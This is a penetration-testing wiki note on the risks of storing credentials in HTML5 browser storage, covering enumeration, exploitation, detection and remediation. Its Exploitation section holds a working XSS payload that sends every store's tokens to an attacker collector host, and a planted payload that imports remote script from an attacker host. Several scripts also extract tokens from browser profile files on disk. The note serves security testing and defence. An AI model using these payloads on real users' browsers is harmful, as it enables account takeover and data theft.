# HTML5 Storage Risks

`localStorage`, `sessionStorage` and IndexedDB give a web application megabytes of persistent client-side storage with no equivalent of the `HttpOnly` cookie flag, which means anything an application keeps there is readable by any script that ever runs in that origin.

> [!warning] Authorized use only
> The techniques below read and exfiltrate whatever a real browser profile is holding for a target origin — session tokens, personal data, cached API responses. Run them only against applications in a signed engagement scope, using test accounts that were issued to you, and in a browser profile you control. Never point a storage-exfiltration payload at another person's session, and never leave one deployed after the test window closes.

---

## Overview

The Web Storage API gave developers something cookies never offered: a simple synchronous key/value store, per origin, several megabytes deep, that is never sent to the server. IndexedDB added a structured, asynchronous, much larger version of the same idea. Both are legitimately useful — offline caches, draft state, UI preferences, feature flags.

The security problem is what teams put there instead. Session identifiers, JWTs, OAuth access and refresh tokens, API keys, cached PII, and occasionally card data all end up in `localStorage`, usually because someone reasoned: *storage is not automatically attached to requests, therefore it is immune to CSRF, therefore it is safer than a cookie.*

The first two steps of that argument are correct. The conclusion is not, and the reason is a single structural fact:

> **A cookie can be made unreadable by JavaScript. A storage entry cannot.**

`HttpOnly` is not a hardening option that storage happens to lack — there is no mechanism in the platform that could provide it, because the entire point of the Web Storage API is that scripts read and write it. So the trade being made is: *exchange a problem the platform already solved (CSRF, addressed by `SameSite`, `__Host-` prefixes and tokens) for a problem the platform cannot solve (script read access).* Every [[Cross-Site-Scripting(XSS)]] finding on that origin — reflected, stored, DOM-based, or in a third-party script you did not audit — becomes a complete session compromise instead of a scoped one.

That is the whole of this note's argument. What follows is the mechanics, the honest comparison table, how to find storage misuse during a test, what to do with it, and how to fix it without hand-waving at "just don't have XSS".

---

## How It Works

### The three stores, and a fourth

| | Lifetime | Scope | Sent with requests? | Readable by JS | Typical quota | API style |
| --- | --- | --- | --- | --- | --- | --- |
| **Cookie** | `Expires` / `Max-Age`, or session | Origin, relaxable to a domain via `Domain=`, narrowable via `Path=` | **Yes, automatically** | Only if `HttpOnly` is absent | ~4 KB per cookie | `document.cookie`, `Set-Cookie` |
| **`localStorage`** | Until explicitly cleared — survives browser restart | Strict origin (scheme + host + port) | No | **Always** | ~5–10 MB per origin | Synchronous, strings only |
| **`sessionStorage`** | Until the tab closes | Strict origin, **per top-level browsing context** | No | **Always** | ~5–10 MB per origin per tab | Synchronous, strings only |
| **IndexedDB** | Until explicitly cleared | Strict origin | No | **Always** | Large; quota-managed, often a percentage of free disk | Asynchronous, structured clone |
| **Cache Storage** (Service Worker) | Until explicitly cleared | Strict origin, secure contexts only | No | **Always** | Quota-managed | Asynchronous, stores whole `Response` objects |

Cache Storage is the one testers forget. A service worker that caches authenticated API responses puts full response bodies — including everything the endpoint returned about the user — into a store that any script in the origin can enumerate.

### Origin scoping, and a common misconception

All of these are keyed on the **full origin**: scheme, host, and port. Three consequences that matter in practice:

- `http://target.example` and `https://target.example` have **separate** stores. A token written over HTTPS is not readable by a script running on the plaintext version — but a mixed-content or downgrade path can still write a *different* token into the plaintext origin's store and confuse the application.
- `app.target.example` cannot read `target.example`'s storage. This is stricter than cookies, where `Domain=target.example` deliberately shares across subdomains. So a compromised subdomain steals cookies but not storage — one of the few points in storage's favour.
- **`document.domain` never relaxed storage access.** This is a persistent misconception carried over from the cookie model. Setting `document.domain` historically loosened same-origin *scripting* between related documents; it never made `localStorage` shared. It is also now heavily restricted in Chromium, so do not rely on it in either direction.

### Storage partitioning

Since **Chrome 115**, Chromium partitions storage in third-party contexts: an iframe from `widget.example` embedded in `a.example` and in `b.example` gets two separate `localStorage`, `sessionStorage` and IndexedDB partitions, keyed by *top-level site plus origin* rather than by origin alone. Firefox achieves the equivalent through Total Cookie Protection.

Read what this does and does not change:

- It **does** break cross-site tracking and cross-site storage side channels through embedded third-party frames.
- It **does not** change anything about first-party XSS. A script running in the top-level `target.example` document reads the unpartitioned first-party store in full. Partitioning is a privacy control, not an XSS mitigation.

### `sessionStorage` is per-tab, not per-session

The name is misleading. `sessionStorage` is scoped to the top-level browsing context, so:

- Two tabs on the same origin have two independent stores.
- Duplicating a tab **copies** the `sessionStorage` into the new tab in current Chromium and Firefox — so "it dies with the tab" is not a security boundary a user can reason about.
- A window opened with `rel="noopener"` or `window.open(..., 'noopener')` starts with an empty store.
- It survives a page reload and a same-origin navigation, so it is not meaningfully shorter-lived than a session cookie within one tab.

`sessionStorage` is genuinely better than `localStorage` for token material — it does not survive a browser restart, which closes the shared-machine window — but it is identically readable by script, so it does not change the XSS analysis at all.

### Clearing it

`Clear-Site-Data` is the server-side lever. Per MDN, the `"storage"` directive removes all DOM storage for the origin — `localStorage.clear()`, `sessionStorage.clear()`, `IDBFactory.deleteDatabase()` for each database, service worker unregistration, and FileSystem API data. The header is available only in secure contexts, and MDN marks it Baseline Widely available since September 2023.

```http
HTTP/1.1 204 No Content
Clear-Site-Data: "cache", "cookies", "storage", "executionContexts"
```

Sending that on the logout response is the single most under-used control in this whole area.

---

## Finding It

### Enumerate what an origin holds

Burp Suite is **not installed on this machine**, so the DevTools Application panel plus console scripting is the working route. Paste this into the console on the target origin — it dumps all three stores including every IndexedDB object store:

```javascript
// storage-dump.js — enumerate everything this origin is holding
(async () => {
  const out = { origin: location.origin, local: {}, session: {}, idb: {}, caches: {} };

  for (let i = 0; i < localStorage.length; i++) {
    const k = localStorage.key(i);
    out.local[k] = localStorage.getItem(k);
  }
  for (let i = 0; i < sessionStorage.length; i++) {
    const k = sessionStorage.key(i);
    out.session[k] = sessionStorage.getItem(k);
  }

  // indexedDB.databases() is Baseline 2024 — present in current Chrome, Edge,
  // Firefox and Safari, absent from older Firefox, where you must know the name.
  const dbs = indexedDB.databases ? await indexedDB.databases() : [];
  for (const { name } of dbs) {
    const db = await new Promise(res => {
      const r = indexedDB.open(name);
      r.onsuccess = () => res(r.result);
      r.onerror   = () => res(null);
    });
    if (!db) continue;
    out.idb[name] = {};
    for (const store of Array.from(db.objectStoreNames)) {
      out.idb[name][store] = await new Promise(res => {
        const r = db.transaction(store, 'readonly').objectStore(store).getAll();
        r.onsuccess = () => res(r.result);
        r.onerror   = () => res('<unreadable>');
      });
    }
    db.close();
  }

  if (window.caches) {
    for (const key of await caches.keys()) {
      const c = await caches.open(key);
      out.caches[key] = (await c.keys()).map(r => r.url);
    }
  }

  console.log(JSON.stringify(out, null, 2));
})();
```

Then triage the keys. What you are looking for, in rough order of severity:

| Key pattern | What it usually is |
| --- | --- |
| `token`, `access_token`, `id_token`, `jwt`, `bearer` | A bearer credential — decode it and check `exp` |
| `refresh_token` | Worse than an access token: long-lived and mints new ones |
| `auth`, `session`, `sid`, `user` | Session identifier or a serialised user object including roles |
| `apiKey`, `api_key`, `client_secret`, `pk_`/`sk_` prefixes | Third-party service credentials |
| `oidc.user:https://...`, `msal.<clientid>.*`, `@@auth0spajs@@::...` | Library-managed token caches (see below) |
| `persist:root`, `redux-persist:*` | A whole Redux store, frequently containing the user record and cached API data |
| `localforage/*` | A `localForage` wrapper — check both `localStorage` and IndexedDB |

### Library configuration is the fastest tell

Most token-in-storage findings come from one configuration line in an authentication SDK, not from bespoke code. Grep the bundles for these:

```bash
# Pull the JS bundles first, then grep them together
curl -sS https://target.example/ | grep -oE 'src="[^"]+\.js"' | cut -d'"' -f2 > bundles.txt
grep -HniE "localStorage|sessionStorage|indexedDB\.open|localforage|redux-persist" ./*.js

# Authentication-library knobs that decide where the token lands
grep -HnoE "cacheLocation\s*:\s*['\"](localstorage|localStorage)['\"]" ./*.js   # Auth0 SPA SDK
grep -HnoE "cacheLocation\s*:\s*['\"]localStorage['\"]" ./*.js                  # MSAL browser
grep -HnoE "WebStorageStateStore|userStore\s*:" ./*.js                          # oidc-client / oidc-client-ts
grep -HnoE "storeAuthStateInCookie" ./*.js                                      # MSAL fallback flag
```

Each of those defaults to `sessionStorage` or in-memory in current versions and was explicitly changed to `localStorage` by whoever wrote the line — usually to survive a page refresh. That is the design decision to challenge in the report. Feed the bundle list into [[Analyzing-JavaScript-Files]] for the wider sweep.

### Confirm the persistence window

The finding is much stronger when you show *when* the data is readable, not just that it is:

```javascript
// Before login
Object.keys(localStorage);
// -> []

// After login
Object.keys(localStorage);
// -> ["access_token", "refresh_token", "user"]

// After clicking "Sign out"
Object.keys(localStorage);
// -> ["access_token", "refresh_token", "user"]     <-- the actual finding
```

Then prove the token still works:

```http
GET /api/v1/me HTTP/1.1
Host: api.target.example
Authorization: Bearer eyJhbGciOiJSUzI1NiIsInR5cCI6IkpXVCJ9...
Accept: application/json

HTTP/1.1 200 OK
Content-Type: application/json

{"id":4471,"email":"pentest-a@target.example","roles":["staff"]}
```

```bash
curl -sS -H "Authorization: Bearer ${TOKEN}" https://api.target.example/api/v1/me
```

A `200` after logout is two findings at once: a storage-hygiene problem and a server-side token-revocation problem. The second is usually the more serious. See [[Logout-and-Session-Timeout-Testing]] and [[Session-Management-Vulnerabilities]].

### Reading it off disk

On a shared or seized machine, the store is a file. Layouts change between browser versions, so confirm before quoting a path:

```bash
# Chromium-family localStorage is a LevelDB directory
ls ~/.config/google-chrome/Default/Local\ Storage/leveldb/
strings ~/.config/google-chrome/Default/Local\ Storage/leveldb/*.log | grep -i token

# Firefox: legacy localStorage lived in webappsstore.sqlite; current versions use
# per-origin data.sqlite under storage/default/<origin>/ls/
find ~/.mozilla/firefox -name 'webappsstore.sqlite' -o -path '*/ls/data.sqlite'
```

```python
#!/usr/bin/env python3
"""ff-localstorage.py — dump a Firefox webappsstore.sqlite localStorage file."""
import sqlite3, sys

con = sqlite3.connect(f'file:{sys.argv[1]}?immutable=1', uri=True)
for scope, key, value in con.execute('SELECT scope, key, value FROM webappsstore2'):
    print(f'{scope}\t{key}\t{value[:120]}')
```

This is the concrete argument against `localStorage` on kiosk, clinical, retail and call-centre workstations: the token is on disk, unencrypted, after the user has walked away.

---

## Exploitation

### One XSS, total compromise

This is the payload the whole class reduces to. It empties every store in the origin and posts it to a collector:

```javascript
// Storage exfiltration — the standard payload once XSS is proven.
(async () => {
  const bag = { u: location.href, l: { ...localStorage }, s: { ...sessionStorage }, d: {} };

  const dbs = indexedDB.databases ? await indexedDB.databases() : [];
  for (const { name } of dbs) {
    const db = await new Promise(r => {
      const q = indexedDB.open(name);
      q.onsuccess = () => r(q.result);
      q.onerror   = () => r(null);
    });
    if (!db) continue;
    bag.d[name] = {};
    for (const s of Array.from(db.objectStoreNames)) {
      bag.d[name][s] = await new Promise(r => {
        const q = db.transaction(s, 'readonly').objectStore(s).getAll();
        q.onsuccess = () => r(q.result);
        q.onerror   = () => r(null);
      });
    }
    db.close();
  }

  navigator.sendBeacon('https://collector.attacker.test/c', JSON.stringify(bag));
})();
```

Two details worth understanding rather than copying:

- `{ ...localStorage }` works because `Storage` exposes its keys as own enumerable properties. It is far shorter than a `key(i)` loop, which matters inside a length-constrained injection point.
- `navigator.sendBeacon` fires during page unload and is not cancelled by navigation, so it survives the victim clicking away. It is also a `POST` to a cross-origin endpoint, which needs no CORS preflight for a simple content type — so `Access-Control-Allow-Origin` on the collector is irrelevant. A `Content-Security-Policy` with a restrictive `connect-src` **does** block it, which is why CSP matters here — see [[Content-Security-Policy]].

Contrast this with the cookie case. With `HttpOnly; Secure; SameSite=Lax`, the same XSS still lets the attacker *act as* the user inside that page, but it cannot extract a portable credential. The attacker is confined to the victim's browser and loses access the moment the tab closes. With a token in `localStorage`, the attacker walks away with a bearer credential usable from anywhere until it expires. That difference — **confined session riding versus portable credential theft** — is the sentence to put in the report.

### Post-logout and shared-device replay

Covered above under Finding It, but it is an exploitation path in its own right: on a shared workstation, the next user opens DevTools, reads `localStorage`, and has the previous user's token. No vulnerability in the application's code is required at all.

### Persistence: storage as a re-infection vector

If any code path reads from storage and reaches a dangerous sink, an attacker who lands XSS once can plant a payload that re-executes on every subsequent page load — a client-side backdoor that survives reloads, tab closes, and browser restarts, and that leaves no server-side artefact.

```javascript
// Vulnerable pattern: storage treated as trusted input
const theme = localStorage.getItem('ui.theme.customCss');
document.getElementById('theme-slot').innerHTML = theme;   // sink
```

Plant once:

```javascript
localStorage.setItem('ui.theme.customCss',
  '<img src=x onerror="import(\'https://attacker.test/s.js\')">');
```

The lesson generalises: **data read out of client-side storage is untrusted input**, exactly like a query parameter. It has a source (a previous script execution) that is not necessarily your application. Treat every storage read as a taint source in [[DOM-Based-Cross-Site-Scripting]] analysis, and see [[Prototype-Pollution-Gadgets]] for the same pattern with a different source.

### Storage as a `postMessage` and clobbering amplifier

An origin that stores security-relevant state — `isAdmin`, `featureFlags`, an entitlement list — and later trusts it for a client-side decision has moved an authorisation check to a store the user fully controls. Editing `localStorage` in DevTools is not a "vulnerability" by itself, but it is the fastest way to discover a client-side authorisation check that should have been server-side. See [[Client-Enforced-Constraint-Bypass]] and [[Access-Control-Vulnerabilities-in-Web-Applications]].

### The honest cookies-versus-storage verdict

Do not present this as a rule; present it as a trade with a clear winner for credentials.

| Concern | Cookie (`HttpOnly; Secure; SameSite`) | `localStorage` / `sessionStorage` |
| --- | --- | --- |
| Readable after XSS | **No** (with `HttpOnly`) | **Yes, always** |
| CSRF exposure | Mitigated by `SameSite` + `__Host-` + tokens | None — nothing is auto-attached |
| Sent to the right place automatically | Yes, and to subdomains if `Domain=` is set | No — the app must attach it, which is also a leak risk if it attaches it too widely |
| Survives browser restart | Only if persistent | `localStorage`: yes. `sessionStorage`: no |
| Server can revoke or clear | `Set-Cookie` with an expired value, `Clear-Site-Data` | `Clear-Site-Data` only |
| Size | ~4 KB | Megabytes |
| Cross-origin API from a different origin | Needs `SameSite=None; Secure` + CORS credentials | Works with a manual `Authorization` header |

That last row is the real reason teams choose storage: an SPA at `app.target.example` calling an API at `api.partner.example` finds cookies awkward. The answer is not to accept portable credential theft — it is a **backend-for-frontend**: the SPA talks to its own origin with a `__Host-` prefixed `HttpOnly` cookie, and that backend holds the upstream token server-side. Where a BFF is not possible, keep the access token in a JavaScript closure variable (in memory, never persisted) and hold only the refresh token in an `HttpOnly` cookie scoped to the auth origin. Both patterns keep the durable credential out of script reach.

---

## Impact

| Scenario | Severity | Reasoning |
| --- | --- | --- |
| Session token / JWT in `localStorage`, XSS present anywhere on the origin | Critical | Portable credential theft; full account takeover usable from the attacker's own machine. |
| Refresh token in `localStorage` | Critical | Long-lived; mints new access tokens long after the XSS is patched. |
| Third-party API key or client secret in storage | High to critical | Direct abuse of the downstream service, often billable and outside the app's logging. |
| Token still present and valid after logout | High | Shared-device compromise with no application vulnerability required; usually reveals missing server-side revocation. |
| PII or cached authenticated API responses in IndexedDB or Cache Storage | Medium to high | Bulk personal data readable by any script; a data-protection issue as much as a security one. |
| Storage read flowing into an HTML or script sink | High | Persistent client-side code execution surviving reloads. |
| Authorisation state (`isAdmin`, entitlements) kept in storage and trusted | High | Client-enforced authorisation; trivially edited. |
| Token in `sessionStorage` rather than `localStorage` | Medium to high | Identical XSS exposure; narrower shared-device window. |
| Non-sensitive UI preferences in `localStorage` | Informational | Intended use of the API. |

Severity here is driven almost entirely by whether the origin has an XSS path and whether the stored value is a portable credential. State both explicitly rather than reporting "sensitive data in localStorage" as a standalone medium — see [[Informational-Only-Issues]].

---

## Detection

Client-side theft leaves little on the server, so detection has to key on the consequences and on positive assertions.

- **CSP violation reports are the earliest signal.** A `report-to` / `report-uri` endpoint with a restrictive `connect-src` records the exfiltration attempt itself — the blocked `sendBeacon` to `collector.attacker.test` appears as a violation with the attacker's collector in `blocked-uri`. Alert on any violation naming an unknown host; that is an attempted or successful injection, not noise.
- **Token replay from a new context.** A bearer token first seen from a residential IP and a Chrome User-Agent that suddenly appears from a datacentre ASN with a `python-requests` or `curl` User-Agent is stolen-credential use. Bind an observation of IP, ASN and User-Agent to each token at issue time and alert on divergence.
- **Use after logout.** If the logout endpoint records a revocation and the token is still accepted, that is a control failure, not a detection. If revocation is implemented, alert on presentation of a revoked token — it means someone captured it.
- **Volume anomalies on read-heavy endpoints.** A stolen token replayed by an automated scraper produces a request pattern no browser produces: no static asset fetches, no `Referer`, perfectly regular timing, sequential resource IDs.
- **Assert storage contents in end-to-end tests.** This is the control that actually prevents the finding. Add to the CI browser suite:

```javascript
// Playwright/Puppeteer assertion — run after the logout step
const leftover = await page.evaluate(() => ({
  local:   Object.keys(localStorage),
  session: Object.keys(sessionStorage),
}));

const ALLOWED = ['ui.theme', 'ui.locale', 'consent.analytics'];
const bad = [...leftover.local, ...leftover.session].filter(k => !ALLOWED.includes(k));
if (bad.length) throw new Error(`storage not cleared on logout: ${bad.join(', ')}`);
```

An allowlist rather than a denylist, so a newly introduced `access_token` key fails the build on the day it is added rather than at the next penetration test.

- **Assert the logout response carries `Clear-Site-Data`.** A one-line contract test; its absence is the difference between "we clear storage in the SPA if the SPA runs" and "the browser clears it regardless".
- **Inventory third-party scripts.** Every script tag on the origin can read the entire store. Maintain the list, pin it with Subresource Integrity where the resource is versioned, and treat an unexpected addition as an incident. This is where storage-theft actually happens in the wild — not through a bespoke XSS, but through a compromised analytics or tag-manager script.

---

## Remediation

1. **Put session material in cookies, correctly flagged.** This is the fix; everything else is mitigation.

```http
Set-Cookie: __Host-session=<opaque-value>; Path=/; Secure; HttpOnly; SameSite=Lax
```

The `__Host-` prefix is enforced by the browser: it requires `Secure`, requires `Path=/`, and forbids a `Domain` attribute — so the cookie cannot be set by, or shared with, a sibling subdomain. That closes the subdomain-compromise path that plain cookies leave open. See [[Cookie-Attributes]].

2. **Where a cookie is genuinely impossible, do not persist the credential.** Hold the access token in a module-scoped closure variable — in memory, gone on reload — and obtain a fresh one via a refresh call authenticated by an `HttpOnly` cookie on the auth origin. The token is then unreadable from disk and unavailable to a script that runs before your bundle initialises.
3. **Prefer a backend-for-frontend.** The SPA authenticates to its own origin with a cookie; the BFF holds upstream tokens server-side and attaches them. This removes browser-side token storage from the design entirely, and it is the pattern to recommend when a team pushes back that "SPAs need localStorage".
4. **Clear on logout from the server, not just from the client.**

```http
HTTP/1.1 204 No Content
Clear-Site-Data: "cache", "cookies", "storage", "executionContexts"
```

Secure contexts only. Pair it with actual server-side revocation — clearing the browser does nothing about a token already copied. Short access-token lifetimes with server-side refresh-token revocation limit the damage window when copying has already happened.

5. **Never store secrets, PII, or payment data client-side.** If the application needs the user's address on the next page, fetch it; do not cache it in IndexedDB. Cached authenticated responses in Cache Storage deserve the same scrutiny — scope the service worker's cache to genuinely public resources.
6. **Treat every storage read as untrusted input.** Validate its shape, and never pass it to `innerHTML`, `eval`, `Function`, `document.write`, `setTimeout(string)`, or a framework's raw-HTML escape hatch. [[Trusted-Types]] enforces this at the platform level and is the strongest available control.
7. **Keep authorisation server-side.** Storage may hold a *hint* about what UI to render; it must never be the thing that decides whether an action is permitted. See [[Client-Enforced-Constraint-Bypass]].
8. **Shrink the XSS surface**, because storage exposure is entirely downstream of it: a strict [[Content-Security-Policy]] with `connect-src` limited to your own API hosts, Trusted Types, contextual output encoding, and Subresource Integrity on every third-party script.
9. **Audit the SDK configuration line.** For Auth0, MSAL, `oidc-client-ts` and similar, confirm the cache location is in-memory or `sessionStorage` and that nobody set it to `localStorage` to fix a refresh bug. Record the decision so the next developer does not silently revert it.
10. **Make it testable.** The E2E assertion and the `Clear-Site-Data` contract test above turn a one-off remediation into a permanent property of the build.

---

## References

- [MDN — Web Storage API](https://developer.mozilla.org/en-US/docs/Web/API/Web_Storage_API) — `localStorage` and `sessionStorage` semantics and scoping.
- [MDN — IndexedDB API](https://developer.mozilla.org/en-US/docs/Web/API/IndexedDB_API)
- [MDN — `IDBFactory.databases()`](https://developer.mozilla.org/en-US/docs/Web/API/IDBFactory/databases) — Baseline 2024; available across current browsers since May 2024.
- [MDN — `Clear-Site-Data`](https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Clear-Site-Data) — directives, what `"storage"` clears, secure-context requirement.
- [MDN — `CacheStorage`](https://developer.mozilla.org/en-US/docs/Web/API/CacheStorage)
- [MDN — `Navigator.sendBeacon()`](https://developer.mozilla.org/en-US/docs/Web/API/Navigator/sendBeacon)
- [WHATWG HTML Standard — Web storage](https://html.spec.whatwg.org/multipage/webstorage.html) — the normative definition of both stores.
- [Privacy Sandbox — Storage Partitioning](https://privacysandbox.google.com/cookies/storage-partitioning) — partitioning enabled for all users from Chrome 115.
- [OWASP Cheat Sheet Series — HTML5 Security](https://cheatsheetseries.owasp.org/cheatsheets/HTML5_Security_Cheat_Sheet.html) — the local-storage guidance this note expands on.
- [OWASP Cheat Sheet Series — Session Management](https://cheatsheetseries.owasp.org/cheatsheets/Session_Management_Cheat_Sheet.html)
- [OWASP Cheat Sheet Series — DOM-based XSS Prevention](https://cheatsheetseries.owasp.org/cheatsheets/DOM_based_XSS_Prevention_Cheat_Sheet.html)

---

## Related

- [[Misconfiguration-Vulnerabilities]] — the parent configuration checklist this exposure sits alongside.
- [[Cookie-Attributes]] — `HttpOnly`, `Secure`, `SameSite` and the `__Host-` prefix that storage has no equivalent of.
- [[Cookies-vs-Sessions]] — where session state actually lives, and why it matters here.
- [[Cookies-vs-Sessions-vs-Authentication-Tokens-(JWT)]] — the three credential models compared.
- [[Cross-Site-Scripting(XSS)]] — the precondition that turns storage into a credential store for the attacker.
- [[DOM-Based-Cross-Site-Scripting]] — storage reads as a taint source flowing into DOM sinks.
- [[Content-Security-Policy]] — `connect-src` is what blocks the exfiltration beacon.
- [[Trusted-Types]] — platform-level enforcement against storage-to-sink flows.
- [[Prototype-Pollution-Gadgets]] — the same "untrusted client-side state reaching a sink" pattern.
- [[Same-Origin-Policy]] — the origin keying that scopes every store described here.
- [[Session-Management-Vulnerabilities]] — where stolen tokens are spent.
- [[Logout-and-Session-Timeout-Testing]] — proving the post-logout token survival finding.
- [[OAuth-Token-Leakage]] — the OAuth-specific view of tokens ending up somewhere readable.
- [[Client-Enforced-Constraint-Bypass]] — trusting client-held state for authorisation decisions.
- [[Analyzing-JavaScript-Files]] — finding the SDK configuration line that chose `localStorage`.
- [[Client-Side-Security-Review]] — the mini-project that exercises this end to end.
- [[Crypto-and-Configuration/Readme|Cryptography & Configuration]] — parent module hub.
